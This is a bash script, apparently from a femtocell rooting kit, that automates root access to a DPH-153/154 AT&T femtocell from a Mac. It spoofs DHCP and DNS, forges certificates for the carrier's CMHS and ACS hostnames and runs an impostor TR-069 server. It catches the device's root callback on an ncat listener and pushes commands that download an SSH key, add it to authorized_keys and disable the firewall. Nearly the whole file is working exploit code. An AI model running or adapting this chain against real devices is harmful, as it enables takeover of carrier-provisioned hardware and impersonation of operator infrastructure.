#!/usr/bin/env bash
set -euo pipefail

DEBUG=0
if [[ "${1:-}" == "-d" ]]; then DEBUG=1; shift; fi
if [[ $# -ne 0 ]]; then echo "Usage: $0 [-d]" >&2; exit 2; fi

KIT_DIR="$(cd "$(dirname "$0")" && pwd)"
SCRIPTS_DIR="$KIT_DIR/scripts"
RUN_DIR="$KIT_DIR/work/one-shot"
mkdir -p "$RUN_DIR"
NETWORK_LOG="$RUN_DIR/network.log"
ACS_LOG="$RUN_DIR/acs.log"
HTTP_LOG="$RUN_DIR/http.log"
SHELL_LOG="$RUN_DIR/reverse-shell.log"
CHILD_PIDS=()
SUCCESS=0
if [[ -t 1 ]]; then BLUE=$'\033[1;34m'; RESET=$'\033[0m'; else BLUE=''; RESET=''; fi
stage() { printf '\n%bStage %s: %s%b\n' "$BLUE" "$1" "$2" "$RESET"; }
die() { printf '\nERROR: %s\nLogs: %s\n' "$*" "$RUN_DIR" >&2; exit 1; }
cleanup() {
  [[ "$SUCCESS" -eq 1 ]] && return 0
  for pid in "${CHILD_PIDS[@]:-}"; do kill "$pid" 2>/dev/null || true; done
}
trap cleanup EXIT INT TERM

[[ "$(uname -s)" == Darwin ]] || die "This runner must be used on macOS."

stage 1 "Collecting configuration"
echo "Eligible wired Ethernet interfaces:"
WIRED_PORTS=(); WIRED_DEVS=(); WIRED_MACS=()
while IFS='|' read -r port dev mac; do
  [[ -n "$dev" ]] || continue
  WIRED_PORTS+=("$port"); WIRED_DEVS+=("$dev"); WIRED_MACS+=("$mac")
done < <(networksetup -listallhardwareports 2>/dev/null | awk '
  /^Hardware Port:/ { p=$0; sub(/^Hardware Port:[ ]*/, "", p) }
  /^Device:/ { d=$0; sub(/^Device:[ ]*/, "", d) }
  /^Ethernet Address:/ {
    m=$0; sub(/^Ethernet Address:[ ]*/, "", m)
    if (p ~ /(Ethernet|LAN)/ && p !~ /(Wi-Fi|Thunderbolt Bridge)/) print p "|" d "|" m
  }')
[[ "${#WIRED_DEVS[@]}" -gt 0 ]] || die "No wired Ethernet interfaces were found. Connect a USB Ethernet adapter and retry."
for ((i=0; i<${#WIRED_DEVS[@]}; i++)); do
  printf '  %d) %s — %s (%s)\n' "$((i+1))" "${WIRED_PORTS[$i]}" "${WIRED_DEVS[$i]}" "${WIRED_MACS[$i]}"
done
read -r -p "Select the dedicated femtocell Ethernet interface [1-${#WIRED_DEVS[@]}]: " IFACE_CHOICE
IFACE=""
if [[ "$IFACE_CHOICE" =~ ^[0-9]+$ ]] && (( IFACE_CHOICE >= 1 && IFACE_CHOICE <= ${#WIRED_DEVS[@]} )); then
  IFACE=${WIRED_DEVS[$((IFACE_CHOICE-1))]}
else
  for dev in "${WIRED_DEVS[@]}"; do [[ "$IFACE_CHOICE" == "$dev" ]] && IFACE=$dev; done
fi
[[ -n "$IFACE" ]] || die "Select one of the listed wired Ethernet interfaces."
read -r -p "Femtocell MAC address [press Return to detect automatically]: " FEMTO_MAC
if [[ -z "$FEMTO_MAC" ]]; then
  FEMTO_MAC=auto
  echo "The femtocell MAC will be detected from DHCP on $IFACE."
else
  [[ "$FEMTO_MAC" =~ ^([[:xdigit:]]{2}:){5}[[:xdigit:]]{2}$ ]] || die "Invalid MAC address."
  FEMTO_MAC=$(printf '%s' "$FEMTO_MAC" | tr '[:upper:]' '[:lower:]')
fi
while true; do
  read -r -s -p "New femtocell root password: " ROOT_PASSWORD; echo
  read -r -s -p "Confirm root password: " ROOT_PASSWORD_2; echo
  [[ -n "$ROOT_PASSWORD" ]] || { echo "Password cannot be empty."; continue; }
  [[ "$ROOT_PASSWORD" == "$ROOT_PASSWORD_2" ]] && break
  echo "Passwords did not match; try again."
done
unset ROOT_PASSWORD_2

REPO_DIR="$KIT_DIR/DPH153-AT"
umask 077
CONFIG_FILE="$KIT_DIR/config.env"
if [[ -e "$CONFIG_FILE" && ! -w "$CONFIG_FILE" ]]; then
  echo "Repairing ownership of an existing sudo-created config.env..."
  sudo chown "$(id -u):$(id -g)" "$CONFIG_FILE" || die "Could not repair $CONFIG_FILE ownership."
fi
[[ -w "$KIT_DIR" ]] || die "Kit directory is not writable: $KIT_DIR"
printf "IFACE='%s'\nFEMTO_MAC='%s'\nREPO_DIR='%s'\n" "$IFACE" "$FEMTO_MAC" "$REPO_DIR" > "$CONFIG_FILE"

stage 2 "Installing and preparing server components"
echo "macOS may display a Password prompt during this stage."
echo "Enter your Mac computer login password — not the femtocell password."
if [[ "$DEBUG" -eq 1 ]]; then
  "$SCRIPTS_DIR/01-install.sh" 2>&1 | tee "$RUN_DIR/install.log" || die "Installation failed."
else
  "$SCRIPTS_DIR/01-install.sh" >"$RUN_DIR/install.log" 2>&1 || { tail -80 "$RUN_DIR/install.log"; die "Installation failed."; }
fi
sudo -v
# Long regional endpoint rotations can outlast macOS's sudo timestamp.  Refresh
# it non-interactively so a late certificate/ACS restart never pauses at a
# hidden password prompt while diagnostic logs continue scrolling.
( while true; do sudo -n true 2>/dev/null || exit; sleep 60; done ) &
SUDO_KEEPALIVE_PID=$!; CHILD_PIDS+=("$SUDO_KEEPALIVE_PID")
sudo pkill -f "dnsmasq.*$KIT_DIR/work/dnsmasq.conf" 2>/dev/null || true
sudo pkill -f "$KIT_DIR/work/acs/acs_tr069.py" 2>/dev/null || true
pkill -f 'http.server 8080.*192.168.154.11' 2>/dev/null || true
pkill -f 'ncat.*192.168.154.11.*4444' 2>/dev/null || true

stage 3 "Starting DHCP, DNS, and NTP"
: > "$NETWORK_LOG"
sudo "$SCRIPTS_DIR/02-network-services.sh" >"$NETWORK_LOG" 2>&1 &
NETWORK_PID=$!; CHILD_PIDS+=("$NETWORK_PID")
sleep 2
kill -0 "$NETWORK_PID" 2>/dev/null || { tail -80 "$NETWORK_LOG"; die "Network services failed."; }

if [[ "$DEBUG" -eq 1 ]]; then
  touch "$ACS_LOG" "$HTTP_LOG" "$SHELL_LOG"
  tail -n 0 -F "$NETWORK_LOG" "$ACS_LOG" "$HTTP_LOG" "$SHELL_LOG" 2>/dev/null &
  TAIL_PID=$!; CHILD_PIDS+=("$TAIL_PID")
fi

stage 4 "Waiting for the femtocell and discovering its CMHS hostname"
echo "Power-cycle or reset the femtocell now."
CMHS_HOST=""
for ((attempt=1; attempt<=300; attempt++)); do
  CMHS_HOST=$(sed -nE 's/.*query\[A\] (cmhs[a-z0-9-]+\.wireless\.att\.com).*/\1/p' "$NETWORK_LOG" | tail -1)
  [[ -n "$CMHS_HOST" ]] && break
  sleep 2
done
[[ -n "$CMHS_HOST" ]] || die "No CMHS DNS query was seen within 10 minutes."
echo "Detected CMHS endpoint: $CMHS_HOST"

# Follow the actual DHCPACK. When auto detection was selected, the first client
# on this dedicated direct Ethernet link is the femtocell.
if [[ "$FEMTO_MAC" == "auto" ]]; then
  FEMTO_MAC=$(sed -nE 's/.*DHCPACK\([^)]*\) [0-9.]+ (([[:xdigit:]]{2}:){5}[[:xdigit:]]{2}).*/\1/p' "$NETWORK_LOG" | tail -1)
  [[ -n "$FEMTO_MAC" ]] || die "Could not automatically detect a femtocell MAC from DHCP."
  echo "Detected femtocell MAC: $FEMTO_MAC"
fi
FEMTO_IP=$(sed -nE "s/.*DHCPACK\\([^)]*\\) ([0-9.]+) $FEMTO_MAC.*/\\1/p" "$NETWORK_LOG" | tail -1)
[[ -n "$FEMTO_IP" ]] || die "CMHS traffic was seen, but no DHCPACK for $FEMTO_MAC could be parsed."
printf "FEMTO_MAC='%s'\nFEMTO_IP='%s'\n" "$FEMTO_MAC" "$FEMTO_IP" >> "$CONFIG_FILE"
echo "Femtocell address: $FEMTO_IP"

# The unit may use either legacy ACS name.  Use one already seen during boot;
# otherwise start with the traditional dpewe name and adapt in Stage 7.
ACS_HOST=$(sed -nE 's/.*query\[A\] ((femtocell|dpewe-[a-z0-9-]+)\.wireless\.att\.com).*/\1/p' "$NETWORK_LOG" | tail -1)
ACS_HOST=${ACS_HOST:-dpewe-santa-clara.wireless.att.com}
echo "Initial ACS endpoint: $ACS_HOST"

stage 5 "Generating exact bootstrap certificates"
if [[ "$DEBUG" -eq 1 ]]; then
  "$SCRIPTS_DIR/certpatch.sh" "$CMHS_HOST" "$ACS_HOST" 2>&1 | tee "$RUN_DIR/certpatch.log" || die "Certificate generation failed."
else
  "$SCRIPTS_DIR/certpatch.sh" "$CMHS_HOST" "$ACS_HOST" >"$RUN_DIR/certpatch.log" 2>&1 || { tail -80 "$RUN_DIR/certpatch.log"; die "Certificate generation failed."; }
fi

stage 6 "Preparing persistent SSH and the root callback"
umask 077
[[ -f "$KIT_DIR/work/dph154_root" ]] || ssh-keygen -q -t rsa -b 2048 -f "$KIT_DIR/work/dph154_root" -N '' -C dph154-lab-root
mkdir -p "$KIT_DIR/work/www"
cp -p "$KIT_DIR/work/dph154_root.pub" "$KIT_DIR/work/www/root.pub"
cp -p "$SCRIPTS_DIR/femto-install-key.sh" "$KIT_DIR/work/www/install.sh"
chmod 644 "$KIT_DIR/work/www/root.pub" "$KIT_DIR/work/www/install.sh"

: > "$HTTP_LOG"
"$KIT_DIR/work/venv/bin/python" -m http.server 8080 --bind 192.168.154.11 --directory "$KIT_DIR/work/www" >"$HTTP_LOG" 2>&1 &
HTTP_PID=$!; CHILD_PIDS+=("$HTTP_PID")

NCAT="$(command -v ncat || true)"
[[ -n "$NCAT" ]] || [[ ! -x /opt/homebrew/bin/ncat ]] || NCAT=/opt/homebrew/bin/ncat
[[ -n "$NCAT" ]] || die "ncat is unavailable."

PROVISION_CMDS="$RUN_DIR/provision.commands"
cat > "$PROVISION_CMDS" <<'REMOTE'
set -e
BASE=/var/ipaccess
cp -p "$BASE/nv_env.sh" "$BASE/nv_env.sh.bak-before-root-ssh"
mkdir -p "$BASE/root_home/.ssh"
chmod 700 "$BASE/root_home/.ssh"
KEYS="$BASE/root_home/.ssh/authorized_keys"
if [ -f "$KEYS" ]; then cp -p "$KEYS" "$KEYS.bak-before-root-ssh"; fi
wget -qO "$BASE/root_home/.ssh/new_root.pub" http://192.168.154.11:8080/root.pub
touch "$KEYS"
grep -qxF "$(cat "$BASE/root_home/.ssh/new_root.pub")" "$KEYS" || cat "$BASE/root_home/.ssh/new_root.pub" >> "$KEYS"
chmod 600 "$KEYS"
sed -i '/^\(export \)\?ENV_VERBOSE_CONSOLE_ENABLED=/d' "$BASE/nv_env.sh"
sed -i '/^\(export \)\?ENV_FIREWALL_DISABLED=/d' "$BASE/nv_env.sh"
printf '\nexport ENV_VERBOSE_CONSOLE_ENABLED="TRUE"\nexport ENV_FIREWALL_DISABLED="TRUE"\n' >> "$BASE/nv_env.sh"
sync
echo __DPH_PROVISIONED__
reboot
REMOTE

: > "$SHELL_LOG"
( sleep 1; cat "$PROVISION_CMDS"; sleep 3 ) | "$NCAT" -l 192.168.154.11 4444 >"$SHELL_LOG" 2>&1 &
LISTENER_PID=$!; CHILD_PIDS+=("$LISTENER_PID")

stage 7 "Starting CMHS/ACS and waiting for root provisioning"
: > "$ACS_LOG"
sudo -v
sudo "$SCRIPTS_DIR/04-acs.sh" >"$ACS_LOG" 2>&1 &
ACS_PID=$!; CHILD_PIDS+=("$ACS_PID")
for ((attempt=1; attempt<=600; attempt++)); do
  grep -q '__DPH_PROVISIONED__' "$SHELL_LOG" && break
  OBSERVED_CMHS=$(sed -nE 's/.*query\[A\] (cmhs[a-z0-9-]+\.wireless\.att\.com).*/\1/p' "$NETWORK_LOG" | tail -1)
  OBSERVED_ACS=$(sed -nE 's/.*query\[A\] ((femtocell|dpewe-[a-z0-9-]+)\.wireless\.att\.com).*/\1/p' "$NETWORK_LOG" | tail -1)
  ENDPOINT_CHANGED=0
  if [[ -n "$OBSERVED_CMHS" && "$OBSERVED_CMHS" != "$CMHS_HOST" ]]; then
    echo "Femto rotated CMHS endpoint to $OBSERVED_CMHS."
    CMHS_HOST=$OBSERVED_CMHS
    ENDPOINT_CHANGED=1
  fi
  if [[ -n "$OBSERVED_ACS" && "$OBSERVED_ACS" != "$ACS_HOST" ]]; then
    echo "Femto selected ACS endpoint $OBSERVED_ACS."
    ACS_HOST=$OBSERVED_ACS
    ENDPOINT_CHANGED=1
  fi
  if [[ "$ENDPOINT_CHANGED" -eq 1 ]]; then
    echo "Replacing exact endpoint certificates and restarting the management server."
    sudo pkill -f "$KIT_DIR/work/acs/acs_tr069.py" 2>/dev/null || true
    for ((stop_try=1; stop_try<=20; stop_try++)); do
      kill -0 "$ACS_PID" 2>/dev/null || break
      sleep 0.1
    done
    "$SCRIPTS_DIR/certpatch.sh" "$CMHS_HOST" "$ACS_HOST" >>"$RUN_DIR/certpatch.log" 2>&1 || die "Dynamic endpoint certificate generation failed."
    sudo "$SCRIPTS_DIR/04-acs.sh" >>"$ACS_LOG" 2>&1 &
    ACS_PID=$!; CHILD_PIDS+=("$ACS_PID")
  fi
  sleep 2
done
grep -q '__DPH_PROVISIONED__' "$SHELL_LOG" || die "No root callback completed within 20 minutes."
echo "Root callback succeeded; the femtocell is rebooting."
# Keep the callback socket alive long enough for the already-sent reboot
# command to execute before provisioning services are retired.
sleep 5

# The exploit/provisioning phase is complete.  Leave DHCP/DNS/NTP running so
# the femtocell keeps its lease, but retire every service that is no longer
# needed before concentrating on persistent SSH.
kill "$HTTP_PID" "$LISTENER_PID" 2>/dev/null || true
wait "$HTTP_PID" "$LISTENER_PID" 2>/dev/null || true
# ACS was launched via sudo so a normal-user signal cannot stop it.  Kill the
# privileged process explicitly, then reap its launcher only if it has exited;
# never block the SSH handoff on service cleanup.
sudo kill "$ACS_PID" 2>/dev/null || true
sudo pkill -f "$KIT_DIR/work/acs/acs_tr069.py" 2>/dev/null || true
if ! kill -0 "$ACS_PID" 2>/dev/null; then wait "$ACS_PID" 2>/dev/null || true; fi
echo "Stopped ACS, callback listener, and temporary HTTP server."

stage 8 "Connecting to root SSH after reboot"
SSH_OPTS=(
  -i "$KIT_DIR/work/dph154_root"
  -o KexAlgorithms=diffie-hellman-group1-sha1
  -o HostKeyAlgorithms=ssh-rsa
  -o PubkeyAcceptedAlgorithms=ssh-rsa
  -o Ciphers=aes128-cbc
  -o MACs=hmac-sha1
  -o Compression=no
  -o StrictHostKeyChecking=accept-new
  -o UserKnownHostsFile="$RUN_DIR/known_hosts"
  -o BatchMode=yes
  -o IdentitiesOnly=yes
  -o PreferredAuthentications=publickey
  # Old Dropbear can spend several seconds waiting on reverse DNS before it
  # presents the shell, so a five-second probe produces false negatives.
  -o ConnectTimeout=20
)
SSH_READY=0
for ((attempt=1; attempt<=60; attempt++)); do
  if [[ "$DEBUG" -eq 1 ]]; then printf 'Root SSH login attempt %d/60...\n' "$attempt"; fi
  SSH_UID=$(ssh "${SSH_OPTS[@]}" "root@$FEMTO_IP" 'id -u' </dev/null 2>/dev/null | tail -1 || true)
  if [[ "$SSH_UID" == "0" ]]; then
    SSH_READY=1
    echo "Root SSH login succeeded; installing the password now."
    break
  fi
  sleep 5
done
[[ "$SSH_READY" -eq 1 ]] || die "Could not authenticate to root SSH with this kit's key after 60 attempts."

stage 9 "Installing the persistent root password"
printf '%s\n' "$ROOT_PASSWORD" | "$SCRIPTS_DIR/07-set-root-password.sh" >"$RUN_DIR/password.log" 2>&1 || {
  tail -80 "$RUN_DIR/password.log"
  unset ROOT_PASSWORD
  die "Password installation failed; key-based SSH remains available."
}
unset ROOT_PASSWORD

# SSH has been verified and the password was installed over that SSH session.
# Nothing in the bootstrap stack is needed now.  Preserve the interface aliases
# so the printed SSH command remains usable for the current lease, but stop all
# server processes started by this runner.
sudo pkill -f "dnsmasq.*$KIT_DIR/work/dnsmasq.conf" 2>/dev/null || true
sudo pkill -f "$SCRIPTS_DIR/ntp_server.py" 2>/dev/null || true
sudo kill "$NETWORK_PID" 2>/dev/null || true
kill "${SUDO_KEEPALIVE_PID:-}" "${TAIL_PID:-}" 2>/dev/null || true
echo "Root password installed; all temporary lab services are stopped."

SUCCESS=1
trap - EXIT INT TERM
stage 10 "Complete"
echo "Persistent root SSH is ready. Use:"
cat <<EOF
ssh -i "$KIT_DIR/work/dph154_root" -o KexAlgorithms=diffie-hellman-group1-sha1 -o HostKeyAlgorithms=ssh-rsa -o PubkeyAcceptedAlgorithms=ssh-rsa -o Ciphers=aes128-cbc -o MACs=hmac-sha1 -o Compression=no root@$FEMTO_IP
EOF
echo
echo "After connecting the femtocell to your router, find its new LAN IP and replace 192.168.1.X:"
cat <<'EOF'
ssh -oKexAlgorithms=+diffie-hellman-group1-sha1 -oHostKeyAlgorithms=+ssh-rsa -oCiphers=+aes128-cbc root@192.168.1.X
EOF
echo
echo "Direct-link helper: $SCRIPTS_DIR/06-ssh-femto.sh"
echo "Diagnostics and logs: $RUN_DIR"
echo "No ACS, callback, HTTP, DHCP, DNS, or NTP processes remain running."
